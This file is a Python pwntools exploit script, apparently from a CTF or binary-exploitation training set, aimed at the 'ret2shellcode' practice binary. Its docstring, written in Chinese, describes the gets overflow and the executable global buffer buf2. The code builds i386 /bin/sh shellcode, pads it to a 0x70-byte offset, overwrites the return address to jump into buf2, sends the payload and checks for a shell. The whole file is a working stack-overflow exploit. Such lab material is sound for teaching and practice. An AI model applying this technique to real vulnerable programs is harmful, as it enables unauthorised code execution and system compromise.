#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2shellcode：main 用 gets 读入栈缓冲区，随后 strncpy 把前 100 字节复制到
全局 buf2（0x804a080）。程序由 execstack 链接，可读页可执行，
把 shellcode 放在 buf2 并让返回地址跳过去即可。

偏移：与 ret2text 相同，buf 到返回地址 0x70 字节。
"""
import os
import sys

from pwn import ELF, asm, context, log, p32, shellcraft

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "..", "common"))
from exp_common import start, verify_shell  # noqa: E402

BUF2 = 0x804A080
OFFSET = 0x70


def main():
    context.clear(arch="i386", os="linux")
    context.log_level = "info"
    elf = ELF("./bin/ret2shellcode", checksec=False)
    log.info("buf2=%#x", elf.symbols["buf2"])

    shellcode = asm(shellcraft.i386.linux.sh())
    log.info("shellcode 长度=%d", len(shellcode))
    assert len(shellcode) <= 100, "strncpy 只复制 100 字节"

    payload = shellcode.ljust(OFFSET, b"\x90") + p32(BUF2)
    p = start("ret2shellcode", "ret2shellcode")
    p.sendline(payload)
    ok = verify_shell(p, "PWNED_ret2shellcode")
    log.success("ret2shellcode %s", "成功" if ok else "失败")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
